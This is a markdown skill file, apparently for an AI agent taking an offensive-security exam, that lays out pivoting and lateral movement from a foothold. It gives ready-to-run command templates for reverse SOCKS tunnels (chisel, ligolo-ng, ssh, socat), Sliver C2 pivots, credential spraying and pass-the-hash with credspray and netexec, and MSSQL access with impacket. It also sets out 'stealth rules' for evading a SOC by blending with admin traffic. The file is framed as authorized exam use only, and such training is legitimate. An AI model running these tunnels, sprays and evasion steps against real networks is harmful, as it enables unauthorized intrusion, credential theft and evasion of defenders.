---
name: phase-pivoting
description: >-
  Phase 4 skill for the OSAI exam: pivoting from a foothold into internal
  networks - tunnel inventory, chisel/ssh/socat/Sliver pivots, proxychains
  discipline, credential-reuse lateral movement, stealth rules, and exit
  criteria. Technique depth: DIRECT_SCRAPE/SKILLS/11 (capstone patterns).
---

# Phase 4 - Pivoting & Lateral Movement

Authorized OSAI exam use only. Work only against assigned targets.

Run this phase when a foothold host can reach networks you cannot (internal
subnets, DB tiers, the DC). Resident references: skill 00 (tokens), skill 12
(evidence), `collection/tools-locations.md` (fixed tool paths),
`collection/c2-sliver.md` (C2 channel that carries pivots),
`collection/reconnaissance.md` (re-run recon against newly reachable hosts).

## 0. Inventory before tunneling

Linux foothold:

```bash
ip route; ip neigh
ss -tpnp
```

Windows foothold (cmd):

```cmd
route print
arp -a
netstat -ano | findstr ESTABLISHED
```

Cross-check with `targets.md` / `credentials.md`: which internal hosts are
known, which credentials are validated where. Every newly reachable host gets
a new token and ledger entry (skill 00 section 7: one token per host).

## 1. Tunnels (pick per constraint)

| Tool | Use when | Basic shape (tokens per skill 00 section 7) |
| :--- | :--- | :--- |
| chisel (reverse SOCKS) | foothold can reach you; need a SOCKS proxy into its network | server: `chisel server --reverse -p <CHISEL_PORT>` on Kali; client on foothold: `chisel client <KALI_OSAI_IP>:<CHISEL_PORT> R:<SOCKS_PORT>:socks` |
| ssh dynamic forward | SSH access to the foothold exists | `ssh -D <SOCKS_PORT> -N <USER>@<FOOTHOLD_IP>` (add `-L`/`-R` for single-port forwards) |
| socat relay | single port forward, no SOCKS needed | `socat TCP-LISTEN:<LOCAL_PORT>,fork TCP:<INTERNAL_IP>:<INTERNAL_PORT>` on the foothold |
| ligolo-ng | full tun interface needed (agent-based, faster than SOCKS for big scans) | Kali (proxy): `ligolo-proxy -selfcert -laddr 0.0.0.0:<LIGOLO_PORT>`; foothold (agent): `ligolo-agent -connect <KALI_OSAI_IP>:<LIGOLO_PORT> -ignore-cert`; see quick-start below |
| Sliver pivots | C2 already on the host | `pivots tcp` / `pivots named-pipe --bind <PIPE>` then generate with `--tcp-pivot`/`--named-pipe`; `portfwd add --remote <INTERNAL_IP>:<PORT>`; `socks5 add` - see `collection/c2-sliver.md` |

One tunnel per purpose; name proxychains configs per tunnel
(`/etc/proxychains_<PURPOSE>.conf`) so you never route the wrong tool through
the wrong pivot.

**ligolo-ng quick-start** (binaries from `collection/tools-locations.md`):

```bash
# Kali (proxy side)
sudo ip tuntap add user kali mode tun ligolo   # once
./ligolo-proxy -selfcert -laddr 0.0.0.0:<LIGOLO_PORT>
# foothold (agent side, run as a low-priv user if needed)
./ligolo-agent -connect <KALI_OSAI_IP>:<LIGOLO_PORT> -ignore-cert
# back on the proxy: select the session, then
session
ifconfig                 # see the foothold's interfaces
start                    # starts the tunnel
# add a route to the internal subnet on Kali
sudo ip route add <INTERNAL_SUBNET> dev ligolo
```

## 2. proxychains discipline

```bash
proxychains -f /etc/proxychains_<PURPOSE>.conf <COMMAND>
```

- `proxy_dns` ON - otherwise DNS leaks resolve internal names from the wrong
  network and scans hit wrong targets.
- nmap through proxychains: **connect scan only** -
  `nmap -sT -Pn -p <PORTS> <INTERNAL_IP>` (single line, paste-safe).
  SYN scans, UDP, and most NSE scripts fail or mislead through a SOCKS proxy.
  `-sV` version detection works through the proxy but slowly and less
  reliably - prefer `-sT -Pn` and banner grabs.
- curl/ffuf/netexec through proxychains work normally; expect latency.
- Verify the tunnel before scanning (single line, paste-safe):
  `proxychains -f /etc/proxychains_<PURPOSE>.conf curl -sI http://<INTERNAL_IP>:<PORT>/`
  must return the expected service banner.

## 3. Lateral movement with ledger credentials

For each newly reachable host, validate credentials from `credentials.md`.
**Credential spraying/validation goes through credspray** (not netexec) -
credspray is the wrapper around nxc that handles spray/no-spray modes, mixed
password/hash files, and dual local+domain auth:

```bash
# paired testing of ONE known cred against a host (protocols: 1=SMB 2=WinRM 3=RDP 4=SSH 5=MSSQL ...)
printf '1,2,3\n' | credspray -t <INTERNAL_IP> -u <USER> -p '<PASSWORD>' -a both --no-spray
# hash auth (NTLM)
printf '1,2\n' | credspray -t <INTERNAL_IP> -u <USER> -H <NTLM_HASH> --no-spray
# spray mode (all users x all passwords from files) - LOCKOUT RISK: only with
# operator approval or against accounts known to have no lockout policy
printf '1,2,4\n' | credspray -t <INTERNAL_IP> -u <USER_FILE> -p <PASS_FILE> --spray
# combined user:pass / user:hash file, paired
printf 'all\n' | credspray -t <INTERNAL_IP> -c <COMBINED_CREDS_FILE> --no-spray
```

Credspray prompts for protocol selection after launch - pipe the selection
(`1,2,3`, `1-5`, or `all`) as shown; it saves successful auths automatically.
Protocols: SMB 445, WinRM 5985, RDP 3389, SSH 22, MSSQL 1433, LDAP 389, FTP 21,
WMI 135, VNC 5900, NFS 2049. Default auth is `both` (local + domain); use
`-a domain` with `<DOMAIN_NB>\<USER>` when the target is domain-joined.

**Post-auth enumeration stays on netexec/smbclient** (credspray only validates
credentials):

```bash
netexec smb <INTERNAL_IP> -u <USER> -p '<PASSWORD>' -d <DOMAIN_NB> --shares
impacket-mssqlclient <DOMAIN_NB>/<USER>:'<PASSWORD>'@<INTERNAL_IP>
```

Tool paths: `collection/tools-locations.md`. Successful auth = new access
level: log it, screenshot it, update ledgers, then re-run
`collection/priv-esc.md` on the new host. Share enumeration
(`--shares`, `smbclient //<INTERNAL_IP>/<SHARE>`) frequently yields the next
credential or objective file directly.

## 4. Stealth rules (pivot phase)

- Blend with legitimate admin traffic: use the ports and protocols the
  environment already uses (WinRM 5985/5986, SMB 445, SSH 22) instead of
  exotic listener ports where possible.
- Minimize new listeners on foothold hosts - each one is a detection surface;
  prefer reverse connections back to Kali.
- Keep tunnel count low and purpose-named; document every tunnel in the
  ledger (`ROUTE / PIVOT` field) with its cleanup command.
- Do not pivot through a host while running loud scans on another - correlate
  your own activity so the SOC sees one coherent admin session, not many.

## 5. Evidence

- Screenshot each tunnel's established state (server + client side where
  possible) with target identity visible.
- Log every tunnel command and every lateral-auth attempt (success AND
  failure) in the activity log - failures explain dead ends later.
- New flags found on internal hosts follow the mandatory flag checkpoint
  (`collection/priv-esc.md` / skill 12 section 6) immediately.

## Exit criteria

- [ ] Every objective-reachable internal host has a token + ledger entry.
- [ ] At least one working route to each required internal segment, documented
      with cleanup commands.
- [ ] All lateral-movement attempts logged; validated creds updated in
      `credentials.md`.
- [ ] Next action chosen: recon the new segment (`collection/reconnaissance.md`),
      escalate on a new host (`collection/priv-esc.md`), or capture objectives.
